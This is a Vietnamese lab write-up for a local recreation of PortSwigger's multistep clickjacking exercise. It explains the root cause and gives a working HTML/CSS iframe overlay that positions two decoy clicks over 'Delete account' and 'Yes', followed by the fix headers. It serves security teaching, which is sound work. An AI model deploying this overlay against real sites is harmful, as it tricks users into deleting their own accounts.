# Lab 2 — Multistep clickjacking

## 1. Nguồn gốc và mục tiêu

Lab local này mô phỏng bài [Multistep clickjacking](https://portswigger.net/web-security/clickjacking/lab-multistep) của PortSwigger Web Security Academy.

Mục tiêu là lừa victim thực hiện hai hành động liên tiếp trên trang account: bấm **Delete account**, sau đó bấm **Yes** trên confirmation page. Bài gốc dùng tài khoản `wiener:peter`, CSRF token và confirmation dialog để minh họa rằng token vẫn không loại bỏ được clickjacking.

## 2. Build và khởi động lab

```powershell
docker compose up --build -d
docker compose ps
docker compose down
```

URL local:

```text
Target:         http://localhost:3222/login
Exploit server: http://localhost:3223
```

Đăng nhập target bằng `wiener:peter` trong cùng Chrome trước khi mở Exploit server. Exploit server có template multistep và nút **Deliver multistep exploit**.

## 3. Phân tích source và root cause

Source vulnerable nằm trong [`clickjacking_app.py`](../../clickjacking_app.py), các handler `account()`, `delete_account()` và `confirm_delete()`.

### Source và untrusted input

Trong account page, server render một form có CSRF token:

```html
<form method='post' action='/delete-account'>
  <input type='hidden' name='csrf' value='...'>
  <button id='delete-account'>Delete account</button>
</form>
```

Token được gửi vào server ở request đầu tiên. Sau khi token hợp lệ, server hiển thị confirmation page với token mới và nút `Yes`.

### Root cause

Root cause không phải là thiếu CSRF token. Root cause là target cho phép được frame và các action nhạy cảm vẫn có thể được kích hoạt bằng click từ iframe. Clickjacking sử dụng phiên hợp lệ của victim, nên token thật vẫn được browser gửi kèm form.

### Sink nguy hiểm

Hai sink của chuỗi tấn công là:

```python
PENDING_CONFIRMATION.add(session)
```

và sau click thứ hai:

```python
DELETED_SESSIONS.add(session)
SOLVED = True
```

Đây là state-changing sink: click của victim làm thay đổi trạng thái account và xóa account.

### Data flow

```mermaid
flowchart LR
    A["Victim logged in as wiener"] --> B["Exploit iframe loads /my-account"]
    B --> C["First decoy click reaches Delete account"]
    C --> D["Valid CSRF token creates confirmation state"]
    D --> E["Iframe renders confirmation page"]
    E --> F["Second decoy click reaches Yes"]
    F --> G["Second CSRF token is submitted"]
    G --> H["Account deletion sink"]
    H --> I["Lab solved"]
```

## 4. Reproduce từng bước

### Step 1 — Đăng nhập và quan sát workflow bình thường

Mở `http://localhost:3222/login`, đăng nhập:

```text
wiener:peter
```

Mở `/my-account`. Quan sát có nút `Delete account`. Bấm nút thật để thấy confirmation page có nút `Yes`.

Mục đích là xác định đây là workflow nhiều bước, không phải một request đơn lẻ.

### Step 2 — Kiểm tra CSRF token

Bắt request `POST /delete-account` bằng Burp:

```http
POST /delete-account HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Cookie: session=...

csrf=...
```

Xác nhận token được server kiểm tra. Sau khi request hợp lệ, response trả về confirmation page và một token mới.

Điều này chứng minh attack không dựa vào việc bỏ qua CSRF validation. Token được dùng hợp lệ trong iframe bằng session cookie của victim.

### Step 3 — Kiểm tra khả năng frame

Target không gửi:

```http
X-Frame-Options: DENY
Content-Security-Policy: frame-ancestors 'none'
```

Do đó, trang `/my-account` có thể nằm trong iframe của Exploit server.

### Step 4 — Tạo multistep overlay

Trong `http://localhost:3223`, chọn `Multistep clickjacking`. Template:

```html
<style>
  iframe {
    position: relative;
    width: 500px;
    height: 700px;
    opacity: 0.1;
    z-index: 2;
  }
  .firstClick, .secondClick {
    position: absolute;
    top: 330px;
    left: 50px;
    z-index: 1;
  }
  .secondClick {
    top: 285px;
    left: 225px;
  }
</style>
<div class="firstClick">Test me first</div>
<div class="secondClick">Test me next</div>
<iframe src="http://localhost:3222/my-account"></iframe>
```

Hai div cần tồn tại vì sau click đầu tiên iframe chuyển sang confirmation page và vị trí nút `Yes` thay đổi.

### Step 5 — Căn chỉnh lần lượt hai click

Giữ opacity `0.1` và mở exploit. Căn `firstClick` sao cho cursor hand nằm trên `Delete account`. Bấm thử để iframe chuyển sang confirmation page.

Sau đó căn `secondClick` sao cho cursor hand nằm trên `Yes`. Nếu layout local khác kích thước trình duyệt, chỉnh `top` và `left`; không thay đổi logic server.

Khi căn đúng, đổi hai nhãn thành `Click me first` và `Click me next`, rồi giảm opacity xuống `0.0001`.

### Step 6 — Deliver exploit và hoàn thành flow

Bấm **Store**, sau đó **Deliver multistep exploit**. Mở exploit và thực hiện:

1. Bấm `Click me first`: form thật gửi CSRF token đầu tiên.
2. Target trả confirmation page trong iframe.
3. Bấm `Click me next`: form thật gửi token thứ hai.
4. Target chuyển account vào trạng thái deleted và banner solved xuất hiện.

Payload không chứa một chuỗi XSS. Payload là HTML/CSS overlay điều khiển vị trí click, còn request hợp lệ được browser tạo trong context của target.

## 5. Vì sao CSRF token không ngăn được attack?

CSRF token ngăn attacker tự dựng request thiếu token hoặc token sai. Nhưng clickjacking không cần attacker biết token. Form thật nằm trong iframe của target, browser lấy token từ DOM và gửi request cùng session cookie khi victim click.

Vì vậy, với clickjacking cần thêm cơ chế ngăn frame như CSP `frame-ancestors` hoặc `X-Frame-Options`.

## 6. Hướng dẫn fix

1. Gửi `Content-Security-Policy: frame-ancestors 'none'` hoặc allowlist chính xác.
2. Dùng `X-Frame-Options: DENY` hoặc `SAMEORIGIN` cho legacy browser.
3. Giữ CSRF token, nhưng không coi token là biện pháp chống clickjacking.
4. Với thao tác hủy account, yêu cầu re-authentication hoặc một bước xác nhận ngoài iframe khi phù hợp.
5. Log các thao tác nhạy cảm và cung cấp cơ chế khôi phục account.

Code header an toàn: [`secure-reference/headers.py`](../../secure-reference/headers.py).

